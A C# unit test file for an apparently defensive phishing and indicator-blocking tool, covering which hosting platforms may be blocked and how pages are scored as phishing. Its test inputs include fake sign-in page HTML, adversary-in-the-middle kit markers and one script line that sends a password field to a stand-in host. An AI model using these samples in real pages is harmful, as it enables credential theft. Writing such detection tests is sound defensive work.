using Microsoft.Extensions.Options;
using NineLives.Core.Configuration;
using NineLives.Core.Models;
using NineLives.Core.Services;
using NineLives.Orchestrator.Defender;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// A platform that many use must not be blocked, but its name says nothing about the page that one customer has put there.
/// </summary>
public sealed class SharedPlatformTests
{
    private const string Password = "<input type='password' name='p'>";

    private static readonly IndicatorPolicy Policy = new(new SsrfGuard(), Options.Create(new DefenderOptions()), Options.Create(new SentinelOptions()));

    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("a.evil-login.workers.dev")]
    [InlineData("evil-login.github.io")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil-login.azurefd.net")]
    [InlineData("evil.blob.core.windows.net")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil.s3.amazonaws.com")]
    [InlineData("evil.s3.dualstack.eu-west-1.amazonaws.com")]
    [InlineData("evil.s3-website-us-east-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("evil.onmicrosoft.com")]
    [InlineData("evil.zendesk.com")]
    [InlineData("evil.wordpress.com")]
    [InlineData("garden.squarespace.com")]
    [InlineData("garden.free.fr")]
    [InlineData("c-24-1-2-3.hsd1.il.comcast.net")]
    [InlineData("evil.garden.gov.uk")]
    [InlineData("evil-8080.app.github.dev")]
    [InlineData("evil.secure.force.com")]
    [InlineData("evil.statuspage.io")]
    [InlineData("evil.crm.dynamics.com")]
    [InlineData("evil.b2clogin.com")]
    [InlineData("evil.eastus.cloudapp.azure.com")]
    [InlineData("a1b2c3.execute-api.us-east-1.amazonaws.com")]
    [InlineData("evil.vercel.app")]
    [InlineData("google.evil.example")]
    public void SiteOfOneCustomer_CanBeBlocked(string host)
    {
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
    }

    /// <summary>Everybody in the organisation uses its service desk.</summary>
    [Theory]
    [InlineData("contoso.zendesk.com")]
    [InlineData("contoso.service-now.com")]
    [InlineData("contoso.onmicrosoft.com")]
    [InlineData("contoso-my.sharepoint.com")]
    [InlineData("contoso.crm6.dynamics.com")]
    [InlineData("www.contoso.com")]
    public void OwnSite_IsNeitherBlockedNorSearched(string host)
    {
        var policy = new IndicatorPolicy(new SsrfGuard(), Options.Create(new DefenderOptions { ProtectedDomains = ["contoso.com"] }), Options.Create(new SentinelOptions()));
        ExtractedIoc[] iocs = [new(IocType.Domain, host, host), new(IocType.Url, $"https://{host}/", host)];

        Assert.All(iocs, ioc => Assert.Equal("belongs to your organisation", policy.GetRefusal(ioc)));
        Assert.Null(DefenderHuntingQuery.Build(iocs, new SsrfGuard(), policy));
        Assert.All(DefenderHuntingQuery.Skipped(iocs, new SsrfGuard(), policy), s => Assert.Equal("belongs to your organisation", s.Reason));

        // A page there that someone has changed can be found
        Assert.Contains($"https://{host}/a", DefenderHuntingQuery.Build([new(IocType.Url, $"https://{host}/a?b=1", host)], new SsrfGuard(), policy));
    }

    /// <summary>Anyone can have the name of the organisation at a hoster, and a short name is that of something else there.</summary>
    [Theory]
    [InlineData("contoso.com.au", "contoso.pages.dev")]
    [InlineData("contoso.com.au", "contoso-my.workers.dev")]
    [InlineData("contoso.com.au", "contoso.azurewebsites.net")]
    [InlineData("contoso.com.au", "contoso.s3.amazonaws.com")]
    [InlineData("drive.com.au", "drive.google.com/file/d/abc")]
    public void OwnNameAtAHoster_CanBeBlocked(string own, string site)
    {
        var policy = new IndicatorPolicy(new SsrfGuard(), Options.Create(new DefenderOptions { ProtectedDomains = [own] }), Options.Create(new SentinelOptions()));

        Assert.Null(policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{site}{(site.Contains('/') ? string.Empty : "/")}", site)));
        Assert.NotNull(DefenderHuntingQuery.Build([new(IocType.Url, $"https://{site}{(site.Contains('/') ? string.Empty : "/login")}", site)], new SsrfGuard(), policy));
    }

    /// <summary>They get into a case with the address of a sender or with a link at the end of an email.</summary>
    [Theory]
    [InlineData("gmail.com")]
    [InlineData("t-online.de")]
    [InlineData("mail.yahoo.com")]
    [InlineData("www.google.de")]
    [InlineData("amazon.co.uk")]
    [InlineData("medium.com")]
    [InlineData("vercel.app")]
    [InlineData("co.uk")]
    [InlineData("www.wordpress.com")]
    [InlineData("webmail.t-online.de")]
    [InlineData("www.gov.uk")]
    [InlineData("my.gov.au")]
    public void SiteOfEverydayUse_IsNotBlocked(string host)
    {
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.Null(DefenderHuntingQuery.Build([new(IocType.Domain, host, host)], new SsrfGuard(), Policy));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/evil", host)));
    }

    [Theory]
    [InlineData("www.zendesk.com")]
    [InlineData("support.service-now.com")]
    [InlineData("pages.dev")]
    [InlineData("github.io")]
    [InlineData("onmicrosoft.com")]
    [InlineData("zendesk.com")]
    [InlineData("wd3.myworkday.com")]
    [InlineData("contoso.sharepoint.com")]
    [InlineData("blob.core.windows.net")]
    [InlineData("z13.web.core.windows.net")]
    [InlineData("s3.amazonaws.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("storage.googleapis.com")]
    [InlineData("raw.githubusercontent.com")]
    [InlineData("login.microsoftonline.com")]
    public void WholePlatform_IsNotBlocked(string host)
    {
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/evil/login.html", host)));
    }

    /// <summary>Most phishing pages are at a hoster, so its good name must not speak for them.</summary>
    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil.eastus.cloudapp.azure.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("storage.googleapis.com")]
    [InlineData("script.google.com")]
    [InlineData("evil.global.ssl.fastly.net")]
    [InlineData("sign-in.example.net")]
    public void PageAtAHoster_IsJudgedLikeAnyOther(string host)
    {
        Assert.True(PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score >= 60);
        Assert.Equal(25, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
        Assert.Equal(ThreatVerdict.Suspicious, new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.html", System.Text.Encoding.ASCII.GetBytes($"<html>{Password}<script>fetch('https://{host}/a', {{ body: p.value }})</script></html>")).Verdict);
    }

    /// <summary>
    /// Kits such as Evilginx pass the real page on and keep the session, so a second factor does not help. The page has no
    /// field for a password before its script has run.
    /// </summary>
    [Theory]
    [InlineData("<title>Anything</title><script>$Config={\"urlGetCredentialType\":\"https://login.garden.example/a\",\"urlPost\":\"/b\"}</script>", 60)]
    [InlineData("<title>Docusign</title><link rel='canonical' href='https://account.docusign.com/'><div id=app></div>", 50)]
    [InlineData("<title>Netflix</title><meta property='og:url' content='https://www.netflix.com/au/login'>" + Password, 50)]
    [InlineData("<title>Sign in</title><link href='https://github.com/login' rel=canonical>" + Password, 50)]
    [InlineData("<!-- saved from url=(0032)https://www.paypal.com/signin?a=1 --><title>Hello</title>" + Password, 50)]
    [InlineData("<title>Staff</title><link rel=canonical href='https://sso.contoso.com/'>" + Password, 50)]
    [InlineData("<title>Our garden</title><link rel=canonical href='https://www.linkedin.com/pulse/our-garden'>", 0)]
    [InlineData("<title>Our shop</title><meta property='og:url' content='https://www.facebook.com/our.garden'>" + Password, 0)]
    [InlineData("<title>Help</title><link rel=canonical href='https://support.google.com/accounts/answer/1'>" + Password, 0)]
    [InlineData("<title>How it works</title><pre>config['urlGetCredentialType'], config['urlPost']</pre>", 0)]
    [InlineData("<title>How it works</title><pre>{\"urlGetCredentialType\":\"a\",\"urlPost\":\"b\"}</pre><script>show()</script>", 0)]
    [InlineData("<title>Members</title><link rel=canonical href='https://www.garden-club.org/login'>" + Password, 0)]
    public void PagePassedOnOrCopied_IsNoticed(string html, int score)
    {
        var page = PageInspector.Inspect(html, new Uri("https://login.garden.example/a"), ["contoso.com"]);

        Assert.Equal(score, page.Score);
        Assert.Equal(score > 0, page.Findings.Any(f => f.Contains(PageInspector.AdversaryInTheMiddle)));
    }

    /// <summary>For the customers of a company. The page is always Microsoft's, but its address is that of the company.</summary>
    [Fact]
    public void RealSignInPageForCustomers_IsNoPhishing() =>
        Assert.Equal(0, PageInspector.Inspect("<title>Sign in to your account</title><script>$Config={\"urlGetCredentialType\":\"/a\",\"urlPost\":\"/b\"}</script>Microsoft", new Uri("https://garden.ciamlogin.com/a")).Score);

    /// <summary>Another sign on the page must not lower what the strongest one counts.</summary>
    [Fact]
    public void WeakerSign_DoesNotHideAStrongerOne() =>
        Assert.Equal(60, PageInspector.Inspect("<title>Sign in to your account</title>Microsoft<link rel=canonical href='https://www.paypal.com/signin'>" + Password, new Uri("https://garden.example/")).Score);

    /// <summary>Companies have more than one address.</summary>
    [Theory]
    [InlineData("https://paypal.me/a", "https://www.paypal.com/signin")]
    [InlineData("https://www.amazon.de/a", "https://www.amazon.com/ap/signin")]
    [InlineData("https://microsoft365.com/a", "https://www.office.com/login")]
    public void OtherAddressOfTheSameBrand_IsNoCopy(string address, string canonical) =>
        Assert.Equal(0, PageInspector.Inspect($"<title>Hello</title><link rel=canonical href='{canonical}'>{Password}", new Uri(address)).Score);

    /// <summary>Customers write their own pages there.</summary>
    [Theory]
    [InlineData("evil-portal.b2clogin.com")]
    [InlineData("evil.blob.core.chinacloudapi.cn")]
    public void CustomPageAtMicrosoft_IsJudgedLikeAnyOther(string host) =>
        Assert.True(PageInspector.Inspect("<title>Sign in to your account</title>Microsoft" + Password, new Uri($"https://{host}/a")).Score >= 60);

    /// <summary>Microsoft lets customers have its sign-in page under a name of their own.</summary>
    [Theory]
    [InlineData("https://login.microsoftonline.com/a")]
    [InlineData("https://login.contoso.com/a")]
    public void RealSignInPage_IsNoPhishing(string address) =>
        Assert.Equal(0, PageInspector.Inspect("<title>Sign in to your account</title><script>$Config={\"urlGetCredentialType\":\"/a\",\"urlPost\":\"/b\"}</script>Microsoft" + Password, new Uri(address), ["contoso.com"]).Score);

    [Theory]
    [InlineData("login.microsoftonline.com")]
    [InlineData("login.windows.net")]
    [InlineData("contoso.okta.com")]
    [InlineData("accounts.google.com")]
    public void SignInOfAKnownProvider_IsNoPhishing(string host)
    {
        Assert.Equal(0, PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score);
        Assert.Equal(0, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
    }

    /// <summary>Nothing of this may reach Sentinel, Defender or the firewall, whoever has called it malicious.</summary>
    [Theory]
    [InlineData(IocType.IpAddress, "10.0.0.5", "private or reserved address")]
    [InlineData(IocType.IpAddress, "::ffff:192.168.1.1", "private or reserved address")]
    [InlineData(IocType.IpAddress, "not an address", "private or reserved address")]
    [InlineData(IocType.IpAddress, "8.8.8.8", "public DNS resolver")]
    [InlineData(IocType.IpAddress, "93.184.216.34", null)]
    [InlineData(IocType.Domain, "fileserver", "private or reserved address")]
    [InlineData(IocType.Domain, "nas.local", "private or reserved address")]
    [InlineData(IocType.Domain, "github.com", "shared platform your organisation depends on")]
    [InlineData(IocType.Domain, "SOAR.Contoso.com", "belongs to your organisation")]
    [InlineData(IocType.Domain, "soar.portal.example", "belongs to your organisation")]
    [InlineData(IocType.Domain, "notcontoso.com", null)]
    [InlineData(IocType.Url, "https://github.com/", "shared platform your organisation depends on")]
    [InlineData(IocType.Url, "https://github.com/*", "shared platform your organisation depends on")]
    [InlineData(IocType.Url, "https://github.com/somebody/file.zip", null)]
    [InlineData(IocType.Url, "http://10.0.0.5/x", "private or reserved address")]
    [InlineData(IocType.Url, "https://www.contoso.com@93.184.216.34/x", null)]
    [InlineData(IocType.Url, "no link", "not an observable indicator")]
    [InlineData(IocType.Email, "ana@example.org", "may be a recipient rather than the sender")]
    [InlineData(IocType.Cve, "CVE-2026-1234", "not an observable indicator")]
    [InlineData(IocType.Sha256, "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", null)]
    public void WhatIsNeverPublished_SaysWhy(IocType type, string value, string? reason)
    {
        var policy = new IndicatorPolicy(new SsrfGuard(), Options.Create(new DefenderOptions { ProtectedDomains = ["contoso.com"] }), Options.Create(new SentinelOptions { PublicPortalBaseUrl = "https://soar.portal.example" }));

        Assert.Equal(reason, policy.GetRefusal(new ExtractedIoc(type, value, value)));
    }
}
